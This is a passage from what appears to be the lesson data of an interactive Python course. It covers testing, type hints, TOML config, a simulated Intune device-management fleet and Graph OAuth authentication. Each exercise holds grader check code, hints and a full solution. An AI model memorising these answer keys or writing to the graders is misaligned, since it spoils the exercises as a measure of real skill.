    hints: ["client = Mock().", "client.get.return_value.json.return_value = {'status': 'up'}.", "Then result = get_status(client, 'h1')."],
    solution: `from unittest.mock import Mock\n\ndef get_status(client, host):\n    resp = client.get(f"https://api/{host}")\n    return resp.json()["status"]\n\nclient = Mock()\nclient.get.return_value.json.return_value = {"status": "up"}\nresult = get_status(client, "h1")\nprint(result)`,
  },
  {
    id: "t2", world: "w24", title: "Table-Driven Tests", xp: 110,
    story: `Good tests cover many cases without copy-paste. You drive one function with a table of (input, expected) rows.`,
    deepDive: `Instead of a test per case, loop a list of cases — the idea behind <code>pytest.mark.parametrize</code>:
<pre>cases = [("short1", False), ("longenough1!", True)]
for pw, expected in cases:
    assert is_strong(pw) is expected</pre>
<p>Table-driven tests make edge cases explicit and easy to extend. (In real projects, <code>@pytest.mark.parametrize("pw,expected", cases)</code> runs each row as its own reported test.)</p>`,
    why: `Covering boundaries (just under/over a limit, empty, malformed) with a compact table is what separates a real test suite from one happy-path check.`,
    keyPoints: [
      "One function, many (input, expected) rows.",
      "pytest.mark.parametrize is the idiomatic form.",
      "Pick boundary and malformed cases deliberately.",
    ],
    references: [
      { title: "pytest — parametrize", url: "https://docs.pytest.org/en/stable/how-to/parametrize.html" },
      { title: "pytest documentation", url: "https://docs.pytest.org/" },
      { title: "Python docs — unittest.mock", url: "https://docs.python.org/3/library/unittest.mock.html" },
    ],
    concept: `<pre>results = [(pw, exp, is_strong(pw)) for pw, exp in cases]
all_pass = all(exp == act for _, exp, act in results)</pre>`,
    task: `Write <code>is_strong(pw)</code> = True when <code>pw</code> is at least 12 chars AND contains a digit. Run it over <code>cases</code> to build <code>results</code> = list of <code>(pw, expected, actual)</code>, and set <code>all_pass</code> True iff every actual matches expected.`,
    starter: `cases = [("short1", False), ("longenough1!", True), ("nodigitshere!!!", False), ("abcdefghijkl9", True)]\n\n# def is_strong(pw): len >= 12 and has a digit\n# results = ... ; all_pass = ...\n`,
    check: `
if 'all_pass' not in globals() or 'results' not in globals():
    _feedback = "Create results and all_pass."
elif all_pass is True and len(results) == 4:
    _passed = True; _feedback = "✅ One function, four cases, all green — table-driven coverage, not a single happy path."
else:
    _feedback = f"Expected all_pass True over 4 cases. Check is_strong (len>=12 AND a digit). Got all_pass={globals().get('all_pass')!r}."
`,
    hints: ["is_strong: len(pw) >= 12 and any(c.isdigit() for c in pw).", "results = [(pw, exp, is_strong(pw)) for pw, exp in cases].", "all_pass = all(exp == act for _, exp, act in results)."],
    solution: `cases = [("short1", False), ("longenough1!", True), ("nodigitshere!!!", False), ("abcdefghijkl9", True)]\n\ndef is_strong(pw):\n    return len(pw) >= 12 and any(c.isdigit() for c in pw)\n\nresults = [(pw, exp, is_strong(pw)) for pw, exp in cases]\nall_pass = all(exp == act for _, exp, act in results)\nprint(all_pass, results)`,
  },
  {
    id: "t3", world: "w24", title: "Type Hints that Help", xp: 110,
    story: `Type hints make intent explicit and let tools catch bugs before runtime — without changing behaviour.`,
    deepDive: `Annotations document the shapes your code expects and power <code>mypy</code>/<code>pyright</code> static checks:
<pre>def risk_score(findings: list[dict]) -> int: ...
name: str | None = None          # Optional
counts: dict[str, int] = {}
</pre>
<p>Hints are ignored at runtime (no speed cost) but a type checker will flag, e.g., passing a <code>str</code> where an <code>int</code> is expected. For structured dicts, <code>TypedDict</code>/<code>dataclass</code> or a <code>Protocol</code> sharpen the contract.</p>`,
    why: `Type hints are expected in modern, reviewable Python. "How would you make this safer to refactor?" — annotate it and run mypy in CI.`,
    keyPoints: [
      "Annotations: params and -> return; ignored at runtime.",
      "Optional is 'X | None'; containers like list[str], dict[str, int].",
      "mypy/pyright turn hints into real bug-catching.",
    ],
    references: [
      { title: "Python docs — typing", url: "https://docs.python.org/3/library/typing.html" },
      { title: "pytest documentation", url: "https://docs.pytest.org/" },
      { title: "Python docs — unittest.mock", url: "https://docs.python.org/3/library/unittest.mock.html" },
    ],
    concept: `<pre>def risk_score(findings: list[dict]) -> int:
    ...</pre>`,
    task: `Write <code>risk_score(findings)</code> <b>with type hints</b> (<code>list[dict]</code> in, <code>int</code> out) that sums severity weights (low=1, med=3, high=5). Set <code>score</code> = the result for the given <code>findings</code> and <code>hints</code> = <code>risk_score.__annotations__</code>.`,
    starter: `findings = [{"severity": "high"}, {"severity": "low"}, {"severity": "med"}]\n\n# def risk_score(findings: list[dict]) -> int: sum low1/med3/high5\n# score = ? ; hints = risk_score.__annotations__\n`,
    check: `
if 'score' not in globals() or 'hints' not in globals():
    _feedback = "Create score and hints."
elif score == 9 and "return" in hints and "findings" in hints:
    _passed = True; _feedback = "🏷️ Correct result AND annotated — readable now, mypy-checkable in CI."
else:
    _feedback = f"Expected score 9 and annotations for 'findings' and 'return'. Got score={globals().get('score')!r}, hints={globals().get('hints')!r}."
`,
    hints: ["Annotate: def risk_score(findings: list[dict]) -> int:", "weights = {'low':1,'med':3,'high':5}; sum weights.get(f['severity'], 0).", "hints = risk_score.__annotations__ exposes the annotations dict."],
    solution: `findings = [{"severity": "high"}, {"severity": "low"}, {"severity": "med"}]\n\ndef risk_score(findings: list[dict]) -> int:\n    weights = {"low": 1, "med": 3, "high": 5}\n    return sum(weights.get(f["severity"], 0) for f in findings)\n\nscore = risk_score(findings)\nhints = risk_score.__annotations__\nprint(score, hints)`,
  },
  {
    id: "t4", world: "w24", title: "Read Config (tomllib)", xp: 100,
    story: `Tools read config, not hardcode it. TOML is the modern Python config format (it's what <code>pyproject.toml</code> uses).`,
    deepDive: `<code>tomllib</code> (standard library, read-only) parses TOML into plain dicts:
<pre>import tomllib
cfg = tomllib.loads(text)        # from a string
# cfg = tomllib.load(open("c.toml","rb"))   # from a file (binary mode)
cfg["server"]["port"]</pre>
<p>Config should be <b>parsed</b>, never executed — same principle as JSON vs pickle. TOML gives typed values (ints, booleans, dates) out of the box.</p>`,
    why: `Config handling shows up in every tool. Knowing tomllib (and that it's parse-only, typed) rounds out json/yaml/toml literacy.`,
    keyPoints: [
      "tomllib.loads(str) / tomllib.load(binary file) -> dict.",
      "Typed values: ints and booleans come back as real types.",
      "Parse config; never exec it.",
    ],
    references: [
      { title: "Python docs — tomllib", url: "https://docs.python.org/3/library/tomllib.html" },
      { title: "pytest documentation", url: "https://docs.pytest.org/" },
      { title: "Python docs — unittest.mock", url: "https://docs.python.org/3/library/unittest.mock.html" },
    ],
    concept: `<pre>cfg = tomllib.loads("[server]\\nport = 8443\\ntls = true")
cfg["server"]["port"]   # 8443 (an int)</pre>`,
    task: `Parse the TOML string <code>raw</code> into <code>cfg</code>, then set <code>port</code> = <code>cfg["server"]["port"]</code> and <code>tls</code> = <code>cfg["server"]["tls"]</code>.`,
    starter: `import tomllib\nraw = "[server]\\nport = 8443\\ntls = true\\n"\n\n# cfg = ? ; port = ? ; tls = ?\n`,
    check: `
if 'port' not in globals() or 'tls' not in globals():
    _feedback = "Create port and tls from the parsed config."
elif port == 8443 and tls is True and isinstance(port, int):
    _passed = True; _feedback = "🧩 Parsed TOML into typed values — port is a real int, tls a real bool."
else:
    _feedback = f"Expected port 8443 (int) and tls True. Got port={globals().get('port')!r}, tls={globals().get('tls')!r}."
`,
    hints: ["cfg = tomllib.loads(raw).", "port = cfg['server']['port'] (already an int).", "tls = cfg['server']['tls'] (already a bool)."],
    solution: `import tomllib\nraw = "[server]\\nport = 8443\\ntls = true\\n"\n\ncfg = tomllib.loads(raw)\nport = cfg["server"]["port"]\ntls = cfg["server"]["tls"]\nprint(port, tls)`,
  },
  {
    id: "t5", world: "w24", title: "Capstone: Typed & Tested Validator", xp: 200,
    story: `No hints. Ship a small validator the way a pro would: type-hinted, and proven with a table of tests.`,
    deepDive: `Combine the world: a clean annotated function plus a table-driven test that proves it on good and bad inputs.`,
    why: `A typed function backed by parametrized tests is the artifact a reviewer trusts and an interviewer wants to see you produce unprompted.`,
    keyPoints: [
      "Annotate the function signature.",
      "Prove it with a table of (input, expected) cases.",
      "Cover invalid inputs, not just valid ones.",
    ],
    references: [
      { title: "Python docs — ipaddress", url: "https://docs.python.org/3/library/ipaddress.html" },
      { title: "pytest documentation", url: "https://docs.pytest.org/" },
      { title: "Python docs — unittest.mock", url: "https://docs.python.org/3/library/unittest.mock.html" },
    ],
    concept: `Write a type-hinted <code>valid_ip</code> and a table test over <code>cases</code>.`,
    task: `Write <code>valid_ip(s: str) -> bool</code> that is True only for a valid IPv4 address (use <code>ipaddress</code>). Run it over <code>cases</code> and set <code>all_pass</code> True iff every result matches, and <code>annotated</code> = whether the function has a <code>return</code> annotation.`,
    starter: `import ipaddress\ncases = [("10.0.0.1", True), ("999.1.1.1", False), ("not-an-ip", False), ("192.168.1.255", True)]\n\n# def valid_ip(s: str) -> bool: ...\n# all_pass = ? ; annotated = "return" in valid_ip.__annotations__\n`,
    check: `
if 'all_pass' not in globals() or 'annotated' not in globals():
    _feedback = "Create all_pass and annotated."
elif all_pass is True and annotated is True:
    _passed = True; _feedback = "🏆 Typed and proven — a validator with a return annotation and a passing test table. Ship it."
else:
    _feedback = f"Expected all_pass True and annotated True. Got all_pass={globals().get('all_pass')!r}, annotated={globals().get('annotated')!r}."
`,
    hints: [],
    solution: `import ipaddress\ncases = [("10.0.0.1", True), ("999.1.1.1", False), ("not-an-ip", False), ("192.168.1.255", True)]\n\ndef valid_ip(s: str) -> bool:\n    try:\n        ipaddress.IPv4Address(s)\n        return True\n    except Exception:\n        return False\n\nall_pass = all(valid_ip(inp) == exp for inp, exp in cases)\nannotated = "return" in valid_ip.__annotations__\nprint(all_pass, annotated)`,
  },

  /* ================= WORLD 5: INTUNE SIMULATOR ================= */
  {
    id: "l21", world: "w5", title: "Meet the Portal", xp: 90,
    deepDive: `The simulator hands you an <code>intune</code> object that behaves like a real device-management SDK. Reading inventory is always step one of automation — you can't act on what you haven't enumerated.
<pre>intune.list_devices()      # -> list of device dicts (the fleet)
intune.get_device("DEV-001")  # one device by id
# each device dict: id, name, os, compliant, managed, owner, lastSeen, tags</pre>
<p>This mirrors Microsoft Graph's <code>deviceManagement/managedDevices</code> collection, where each managed device is a JSON object you read and then act on.</p>`,
    examples: [
      `<b>Count the fleet:</b> <code>len(intune.list_devices())</code>.`,
      `<b>Inspect one:</b> <code>intune.get_device("DEV-001")["compliant"]</code> → its compliance state.`,
    ],
    pitfalls: [
      `<code>list_devices()</code> returns the live objects — mutating a returned dict changes state. Prefer the provided methods (<code>add_tag</code>, etc.) for clean, audited changes.`,
      `Treat inventory as the <i>system of record</i>: read first, decide, then write.`,
      `Device <b>id</b> (DEV-001) is the stable handle; the <b>name</b> is for humans and can change.`,
    ],
    why: `Every Intune/Graph automation starts by listing devices and filtering. "How would you pull all managed devices and act on a subset?" is the exact interview task this builds toward.`,
    keyPoints: [
      "Automation step 1 = enumerate inventory (list_devices).",
      "Each device is a dict; the id is the stable handle.",
      "Mirrors Graph deviceManagement/managedDevices.",
    ],
    references: [
      { title: "Microsoft Graph — managedDevice resource", url: "https://learn.microsoft.com/en-us/graph/api/resources/intune-devices-manageddevice" },
      { title: "Microsoft Graph overview", url: "https://learn.microsoft.com/en-us/graph/overview" },
      { title: "Microsoft Intune documentation", url: "https://learn.microsoft.com/en-us/mem/intune/" },
    ],
    story: `🖥️ Now it gets real. A live object <code>intune</code> holds your fleet — and the panel below shows it. Let's read it.`,
    concept: `The simulator gives you <code>intune</code>:
<pre>intune.list_devices()      # list of device dicts
intune.get_device("DEV-001")
intune.add_tag("DEV-001", "corporate")
intune.set_compliance("DEV-001", True)</pre>
Run the code and watch the <b>Live Intune Portal</b> below react.`,
    task: `Store the number of devices in the fleet in <code>count</code> (use <code>intune.list_devices()</code>).`,
    starter: `# how many devices are enrolled?\ndevices = intune.list_devices()\n\n# count = ?\nprint(devices)\n`,
    check: `
if 'count' not in globals():
    _feedback = "Create count from intune.list_devices()."
elif count == 6:
    _passed = True; _feedback = "6 devices enrolled. You're reading a live system now. 🖥️"
else:
    _feedback = f"Expected 6, got {count}. Use count = len(intune.list_devices())."
`,
    hints: ['Call intune.list_devices()', 'Wrap it in len()', 'Count the devices the portal returns — len() over the fetched list gives the fleet size.'],
    solution: `devices = intune.list_devices()\ncount = len(devices)\nprint(count)`,
  },
  {
    id: "l22", world: "w5", title: "Apply a Tag (for real)", xp: 110,
    deepDive: `Reading is safe; <b>writing</b> is where automation earns its keep. <code>add_tag</code> performs a mutation and records it in an audit trail:
<pre>intune.add_tag("DEV-001", "corporate")   # idempotent: no duplicate tag
intune.get_device("DEV-001")["tags"]      # -> [..., "corporate"]</pre>
<p>In real Intune this maps to updating a device's category/attributes via a Graph <code>PATCH</code> (or an assignment). The key property to design for is <b>idempotency</b> — running it twice shouldn't create duplicates or errors.</p>`,
    examples: [
      `<b>Apply then verify:</b> add the tag, then read the device back and confirm it's present — the write/verify loop.`,
      `<b>Idempotent by design:</b> calling <code>add_tag</code> again with the same tag is a no-op, so reruns are safe.`,
    ],
    pitfalls: [
      `Target by <b>id</b>, not display name — names aren't guaranteed unique or stable.`,
      `Assuming a write succeeded without verifying — check the result or re-read the object.`,
      `Non-idempotent writes (blind appends) create duplicates when a job re-runs after a failure.`,
    ],
    why: `"Write code that applies a tag/category to a device" is a literal Intune interview task. Doing it idempotently and verifying the result is what separates a script from production automation.`,
    keyPoints: [
      "Use the SDK method to mutate (audited), not raw dict edits.",
      "Design writes to be idempotent (safe to re-run).",
      "Target devices by id; verify the change.",
    ],
    references: [
      { title: "Microsoft Graph — Update managedDevice", url: "https://learn.microsoft.com/en-us/graph/api/intune-devices-manageddevice-update" },
      { title: "Idempotency (REST)", url: "https://developer.mozilla.org/en-US/docs/Glossary/Idempotent" },
      { title: "Microsoft Intune documentation", url: "https://learn.microsoft.com/en-us/mem/intune/" },
    ],
    story: `This is the interview moment: write code, run it, and watch the tag <b>appear on the device</b> in the portal below. ✨`,
    concept: `<pre>intune.add_tag("DEV-001", "corporate")</pre>
After you run it, look at LAPTOP-01 (DEV-001) in the portal — the <code>corporate</code> chip lights up.`,
    task: `Apply the tag <code>"corporate"</code> to device <code>"DEV-001"</code>.`,
    starter: `# tag DEV-001 as corporate\n`,
    check: `
_d = intune.get_device("DEV-001")
if _d and "corporate" in _d["tags"]:
    _passed = True; _feedback = "💥 Tag applied in Intune! See the glowing chip on LAPTOP-01 below."
else:
    _feedback = "DEV-001 needs the 'corporate' tag. Use intune.add_tag('DEV-001', 'corporate')."
`,
    hints: ['Use intune.add_tag', 'Two arguments: device id, then tag', 'Call the tag method with the device id first and the tag name second.'],
    solution: `intune.add_tag("DEV-001", "corporate")\nprint(intune.get_device("DEV-001"))`,
  },
  {
    id: "l23", world: "w5", title: "Bulk Tag by Rule", xp: 120,
    deepDive: `Bulk automation = <b>enumerate → filter → act</b>. Loop the fleet, test a condition, call the write for matches:
<pre>for d in intune.list_devices():
    if not d["compliant"]:
        intune.add_tag(d["id"], "review")</pre>
<p>This same shape scales from 3 to 300,000 devices. In the real world you'd add <b>batching</b> (Graph supports <code>$batch</code>) and <b>throttling</b> awareness so you don't hammer the API.</p>`,
    examples: [
      `<b>Rule-based tagging:</b> tag all non-compliant devices "review"; tag all BYOD (unmanaged) "byod".`,
      `<b>Dry run first:</b> print the devices that <i>would</i> be changed before actually writing — a safe operational habit.`,
    ],
    pitfalls: [
      `Over-broad conditions tag the wrong devices — scope the filter precisely and dry-run it.`,
      `At real scale, unbatched per-device calls hit rate limits (HTTP 429) — batch and back off (you'll cover 429 in World 6).`,
      `No logging of what changed makes rollback impossible — record each action.`,
    ],
    why: `This <i>is</i> the day-to-day endpoint-automation job and a classic take-home: "tag/remediate every device matching a policy." Interviewers look for precise filtering + scale-awareness.`,
    keyPoints: [
      "Pattern: enumerate → filter → act, in a loop.",
      "Scales unchanged; add batching/throttling at real scale.",
      "Dry-run and log changes for safety/rollback.",
    ],
    references: [
      { title: "Microsoft Graph — JSON batching ($batch)", url: "https://learn.microsoft.com/en-us/graph/json-batching" },
      { title: "Microsoft Graph — Throttling guidance", url: "https://learn.microsoft.com/en-us/graph/throttling" },
      { title: "Microsoft Intune documentation", url: "https://learn.microsoft.com/en-us/mem/intune/" },
    ],
    story: `Nobody tags 10,000 devices by hand. Loop the fleet and tag by a rule.`,
    concept: `Combine a loop + condition + the API:
<pre>for d in intune.list_devices():
    if not d["compliant"]:
        intune.add_tag(d["id"], "review")</pre>`,
    task: `Tag every <b>non-compliant</b> device with <code>"review"</code>. (Watch several chips appear below.)`,
    starter: `# tag all non-compliant devices "review"\nfor d in intune.list_devices():\n    pass\n`,
    check: `
_bad = [d for d in intune.list_devices() if not d["compliant"]]
_ok = all("review" in d["tags"] for d in _bad)
_clean = all("review" not in d["tags"] for d in intune.list_devices() if d["compliant"])
if _ok and _clean and len(_bad) >= 1:
    _passed = True; _feedback = f"Bulk-tagged {len(_bad)} non-compliant devices. This IS the automation job. 🚀"
elif not _ok:
    _feedback = "Some non-compliant devices are missing the 'review' tag."
else:
    _feedback = "Only non-compliant devices should get 'review' — a compliant one got tagged."
`,
    hints: ['Loop for d in intune.list_devices()', 'if not d["compliant"]:', 'Inside the loop, tag each non-compliant device by passing its id and the review tag.'],
    solution: `for d in intune.list_devices():\n    if not d["compliant"]:\n        intune.add_tag(d["id"], "review")\nprint("done")`,
  },
  {
    id: "l24", world: "w5", title: "Remediate Compliance", xp: 110,
    deepDive: `Detection finds the problem; <b>remediation</b> fixes it. Here you flip a device's state directly:
<pre>intune.set_compliance("DEV-003", True)</pre>
<p><b>Real-world nuance (important for interviews):</b> in actual Intune you don't usually "set compliant = true" by hand — compliance is <i>evaluated</i> against compliance policies (encryption on, OS version, passcode, etc.). Remediation means fixing the <i>underlying</i> setting (or triggering a remediation script), after which the device re-evaluates as compliant. The simulator simplifies this to one call so you can focus on the automation flow.</p>`,
    examples: [
      `<b>Fix then confirm:</b> set compliance, then read the device back and check the badge flipped to compliant.`,
      `<b>Remediation script pattern:</b> detect non-compliant → run fix (e.g., enable BitLocker) → re-check — the loop real tools follow.`,
    ],
    pitfalls: [
      `Don't conflate the simulator's direct flip with real Intune — there, state is policy-driven, not directly settable.`,
      `Remediating the symptom (marking compliant) without fixing the cause is a real-world anti-pattern.`,
      `Always verify post-remediation state rather than assuming success.`,
    ],
    why: `"Walk me through detect-and-remediate" is a core SecOps question. Knowing that Intune compliance is policy-evaluated (not hand-set) shows real platform understanding.`,
    keyPoints: [
      "Remediation = fix the cause, then re-evaluate.",
      "Real Intune compliance is policy-driven, not directly set.",
      "Verify the state after remediating.",
    ],
    references: [
      { title: "Intune — Device compliance policies", url: "https://learn.microsoft.com/en-us/mem/intune/protect/device-compliance-get-started" },
      { title: "Intune — Remediations", url: "https://learn.microsoft.com/en-us/mem/intune/fundamentals/remediations" },
      { title: "Microsoft Intune documentation", url: "https://learn.microsoft.com/en-us/mem/intune/" },
    ],
    story: `IPHONE-22 (DEV-003) got fixed. Flip it to compliant and watch its badge turn green below.`,
    concept: `<pre>intune.set_compliance("DEV-003", True)</pre>`,
    task: `Set device <code>"DEV-003"</code> to compliant (True).`,
    starter: `# mark DEV-003 compliant\n`,
    check: `
_d = intune.get_device("DEV-003")
if _d and _d["compliant"] is True:
    _passed = True; _feedback = "Green badge! Remediation applied to IPHONE-22. ✅"
else:
    _feedback = "DEV-003 should be compliant. Use intune.set_compliance('DEV-003', True)."
`,
    hints: ['Use intune.set_compliance', 'Second arg is True', 'Flip the device to compliant by calling set_compliance with its id and True.'],
    solution: `intune.set_compliance("DEV-003", True)\nprint(intune.get_device("DEV-003"))`,
  },
  {
    id: "l25", world: "w5", title: "Hunt Stale Devices", xp: 140,
    deepDive: `Stale devices (not checked in for weeks) are a real risk — lost/forgotten hardware still holding access. Combine <b>date parsing</b> + <b>loop</b> + <b>write</b>:
<pre>from datetime import datetime
for d in intune.list_devices():
    seen = datetime.strptime(d["lastSeen"], "%Y-%m-%d").date()
    if (NOW - seen).days > 30:
        intune.add_tag(d["id"], "stale")</pre>
<p><code>NOW</code> is provided as "today". Parse the stored date string, subtract to get a <code>timedelta</code>, and threshold on <code>.days</code>.</p>`,
    examples: [
      `<b>30-day threshold:</b> a device last seen 43 days ago → tagged stale; one seen yesterday → left alone.`,
      `<b>Escalate by age:</b> >30 days "stale", >90 days "offboard-candidate" — tiered policy via multiple thresholds.`,
    ],
    pitfalls: [
      `<code>strptime</code> format must match the string exactly ("%Y-%m-%d") or it raises ValueError.`,
      `Timezones: real lastSync is UTC ISO-8601 — normalize before comparing (this sim uses plain dates).`,
      `Boundary bugs: decide clearly whether "exactly 30 days" counts (use > vs >=).`,
    ],
    why: `Stale-device and dormant-account cleanup is a recurring hygiene task and a favorite "automate this" interview prompt — it tests date math + enumeration + action together.`,
    keyPoints: [
      "Parse stored dates with strptime, compare to NOW, threshold on .days.",
      "Real timestamps are UTC ISO-8601 — normalize before math.",
      "Tier thresholds (30/90 days) for graduated response.",
    ],
    references: [
      { title: "Python docs — datetime", url: "https://docs.python.org/3/library/datetime.html" },
      { title: "Intune — Filter by last check-in / clean up devices", url: "https://learn.microsoft.com/en-us/mem/intune/remote-actions/devices-wipe" },
      { title: "Microsoft Intune documentation", url: "https://learn.microsoft.com/en-us/mem/intune/" },
    ],
    story: `Stale devices (not seen in 30+ days) are a security risk. Find and tag them — real date math on live data.`,
    concept: `Each device has <code>lastSeen</code> like <code>"2026-09-15"</code>. Parse it and compare to <code>NOW</code> (already defined as today):
<pre>from datetime import datetime
seen = datetime.strptime(d["lastSeen"], "%Y-%m-%d").date()
if (NOW - seen).days > 30:
    intune.add_tag(d["id"], "stale")</pre>`,
    task: `Tag every device not seen in more than 30 days with <code>"stale"</code>. (Two devices qualify.)`,
    starter: `from datetime import datetime\n\n# tag stale devices (lastSeen > 30 days ago)\nfor d in intune.list_devices():\n    pass\n`,
    check: `
from datetime import datetime as _dtm
_stale_ids = set()
for _d in intune.list_devices():
    _seen = _dtm.strptime(_d["lastSeen"], "%Y-%m-%d").date()
    if (NOW - _seen).days > 30:
        _stale_ids.add(_d["id"])
_tagged = {d["id"] for d in intune.list_devices() if "stale" in d["tags"]}
if _tagged == _stale_ids and len(_stale_ids) == 2:
    _passed = True; _feedback = "Stale fleet flagged with date math on live data. Senior-level move. 🕵️"
else:
    _feedback = f"'stale' should be on exactly {sorted(_stale_ids)}. You tagged {sorted(_tagged)}."
`,
    hints: ['Parse with datetime.strptime(d["lastSeen"], "%Y-%m-%d").date()', 'Compare (NOW - seen).days > 30', 'When the gap crosses 30 days, tag that device as stale using its id.'],
    solution: `from datetime import datetime\n\nfor d in intune.list_devices():\n    seen = datetime.strptime(d["lastSeen"], "%Y-%m-%d").date()\n    if (NOW - seen).days > 30:\n        intune.add_tag(d["id"], "stale")\nprint("done")`,
  },
  {
    id: "l26", world: "w5", title: "Export a CSV Report", xp: 120,
    deepDive: `Reporting turns data into something a human (or Excel) consumes. The shape is a header row plus one row per record:
<pre>report = ["deviceName,compliant"]
for d in intune.list_devices():
    report.append(f"{d['name']},{d['compliant']}")
"\\n".join(report)   # the CSV text</pre>
<p><b>Production note:</b> hand-joining with commas breaks if a field itself contains a comma or quote. Real code uses the <code>csv</code> module (<code>csv.writer</code>) which handles quoting/escaping correctly.</p>`,
    examples: [
      `<b>Manual (fine for simple data):</b> header + <code>f"{name},{compliant}"</code> rows, joined by newlines.`,
      `<b>Robust:</b> <code>import csv, io; w = csv.writer(buf); w.writerow(["deviceName","compliant"])</code> — safe for any field content.`,
    ],
    pitfalls: [
      `Hand-built CSV corrupts when a value contains <code>,</code> <code>"</code> or a newline — use the <code>csv</code> module for real exports.`,
      `Forgetting the header row, or column order drifting between rows.`,
      `Encoding: write files as UTF-8 and open with <code>newline=""</code> to avoid blank lines on Windows.`,
    ],
    why: `Exporting inventory/compliance to CSV for management or audit is a constant ask. Knowing when the stdlib <code>csv</code> module is required (quoting) shows production maturity.`,
    keyPoints: [
      "CSV = header row + one row per record.",
      "Use the csv module for anything with commas/quotes/newlines.",
      "UTF-8 + newline='' when writing files.",
    ],
    references: [
      { title: "Python docs — csv module", url: "https://docs.python.org/3/library/csv.html" },
      { title: "RFC 4180 — CSV format", url: "https://datatracker.ietf.org/doc/html/rfc4180" },
      { title: "Microsoft Intune documentation", url: "https://learn.microsoft.com/en-us/mem/intune/" },
    ],
    story: `Management wants a report. Build CSV rows from the live fleet.`,
    concept: `Build a list of lines, header first:
<pre>report = ["deviceName,compliant"]
for d in intune.list_devices():
    report.append(f"{d['name']},{d['compliant']}")</pre>
Later you'd write this to a file — same shape.`,
    task: `Build <code>report</code>: a list starting with header <code>"deviceName,compliant"</code>, then one <code>"name,compliant"</code> row per device (7 items total).`,
    starter: `# build a CSV report of the fleet\nreport = ["deviceName,compliant"]\n\n`,
    check: `
if 'report' not in globals() or not isinstance(report, list):
    _feedback = "Create a list named report."
elif report[0] == "deviceName,compliant" and len(report) == 7 and "LAPTOP-01,True" in report:
    _passed = True; _feedback = "Report generated. One step from emailing it to the CISO. 📄"
else:
    _feedback = f"Need header + 6 rows (7 total) like 'LAPTOP-01,True'. Got {len(report)} items."
`,
    hints: [
      'Loop the fleet and append one row per device',
      "Row format: f\"{d['name']},{d['compliant']}\"",
      'For each device, append one CSV row built from its name and compliant fields, comma-separated.',
    ],
    solution: `report = ["deviceName,compliant"]\nfor d in intune.list_devices():\n    report.append(f"{d['name']},{d['compliant']}")\nprint("\\n".join(report))`,
  },

  {
    id: "c5", world: "w5", title: "Capstone: Bulk Quarantine", xp: 180,
    story: `No hints. Sweep the live Intune fleet and remediate every non-compliant device — tag it and re-categorise it.`,
    deepDive: `Real endpoint automation against the <code>intune</code> object: enumerate, decide, act, and record. Use <code>intune.list_devices()</code>, <code>intune.add_tag(id, tag)</code>, <code>intune.set_category(id, cat)</code>.`,
    why: `"Automate a bulk remediation" is the core of an endpoint-engineer interview. Enumerate → act → report is the pattern.`,
    keyPoints: ["Enumerate with intune.list_devices().", "Act with add_tag / set_category using the device id.", "Record exactly what you changed."],
    references: [
      { title: "Microsoft Graph — managed devices", url: "https://learn.microsoft.com/en-us/graph/api/resources/intune-devices-manageddevice" },
      { title: "Microsoft Intune documentation", url: "https://learn.microsoft.com/en-us/mem/intune/" },
    ],
    concept: `For every non-compliant device: <code>intune.add_tag(id, "quarantine")</code> and <code>intune.set_category(id, "At Risk")</code>, then collect the names.`,
    task: `Tag every non-compliant device (<code>compliant</code> is False) with <code>"quarantine"</code> and set its category to <code>"At Risk"</code>. Set <code>fixed</code> = the sorted names of the devices you changed.`,
    starter: `# Use the live 'intune' object: list_devices(), add_tag(id, tag), set_category(id, category)\n# fixed = ?\n`,
    check: `
_nc = [d for d in intune.list_devices() if not d["compliant"]]
if 'fixed' not in globals():
    _feedback = "Create fixed."
elif list(fixed) == ["IPHONE-22", "KIOSK-03", "SERVER-01"] and all("quarantine" in d["tags"] and d["category"] == "At Risk" for d in _nc):
    _passed = True; _feedback = "🏆 Bulk remediation done — tagged and re-categorised every non-compliant device."
else:
    _feedback = f"Expected to quarantine IPHONE-22, KIOSK-03, SERVER-01 (tag + category). Got fixed={list(globals().get('fixed', []))}."
`,
    hints: [],
    solution: `fixed = []\nfor d in intune.list_devices():\n    if not d["compliant"]:\n        intune.add_tag(d["id"], "quarantine")\n        intune.set_category(d["id"], "At Risk")\n        fixed.append(d["name"])\nfixed = sorted(fixed)\nprint(fixed)`,
  },

  /* ================= WORLD 6: GRAPH API ================= */
  {
    id: "l27", world: "w6", title: "Get a Token", xp: 110,
    deepDive: `Graph is a REST API protected by OAuth 2.0. For unattended automation you use the <b>client credentials</b> flow: an app registration (with <code>client_id</code>, a <code>client_secret</code> or certificate, and the <code>tenant_id</code>) exchanges those for a short-lived <b>bearer access token</b>.
<pre>token = graph.authenticate(client_id, client_secret, tenant_id)
# real: POST https://login.microsoftonline.com/{tenant}/oauth2/v2.0/token
#       scope = https://graph.microsoft.com/.default</pre>
<p>You then send <code>Authorization: Bearer &lt;token&gt;</code> on every request. No token → HTTP 401. Tokens expire (≈1 hour), so long jobs must refresh.</p>`,
    examples: [
      `<b>App-only vs delegated:</b> client credentials = <i>app-only</i> (no user, runs headless) with application permissions + admin consent.`,
      `<b>Scope:</b> app-only uses <code>/.default</code>, which grants the app permissions configured on the registration.`,
    ],
    pitfalls: [
      `<b>Never hardcode the client secret</b> — load from a secrets manager/Key Vault or use a certificate / managed identity.`,
      `Tokens expire — cache and refresh; don't re-auth on every call, but do handle expiry.`,
      `Wrong tenant or missing admin consent → auth/permission failures that look like 401/403.`,
    ],
    why: `"How does an unattended script authenticate to Graph?" is a standard Intune-automation question. The crisp answer — client credentials flow, bearer token, secret in a vault — signals real experience.`,
    keyPoints: [
      "Client credentials flow = app-only, headless auth.",
      "Exchange client_id/secret/tenant for a short-lived bearer token.",
      "Secrets live in a vault/cert/managed identity, never in code.",
    ],
    references: [
      { title: "Graph — Get access without a user (client credentials)", url: "https://learn.microsoft.com/en-us/graph/auth-v2-service" },
      { title: "Microsoft identity platform — OAuth client credentials", url: "https://learn.microsoft.com/en-us/entra/identity-platform/v2-oauth2-client-creds-grant-flow" },
      { title: "Microsoft Graph documentation", url: "https://learn.microsoft.com/en-us/graph/" },
    ],
    story: `🌐 Real Graph calls need auth first (OAuth2 client credentials). No token = 401.`,
    concept: `<pre>token = graph.authenticate(client_id, client_secret, tenant_id)</pre>
In real life you'd POST to the token endpoint; here <code>graph.authenticate</code> simulates it and stores the token on the client.`,
    task: `Authenticate <code>graph</code> with any non-empty <code>client_id</code>, <code>client_secret</code>, <code>tenant_id</code>. Store the result in <code>token</code>.`,
    starter: `client_id = "app-1234"\nclient_secret = "s3cr3t"\ntenant_id = "contoso.onmicrosoft.com"\n\n# token = ?\n`,
    check: `
if 'token' not in globals():
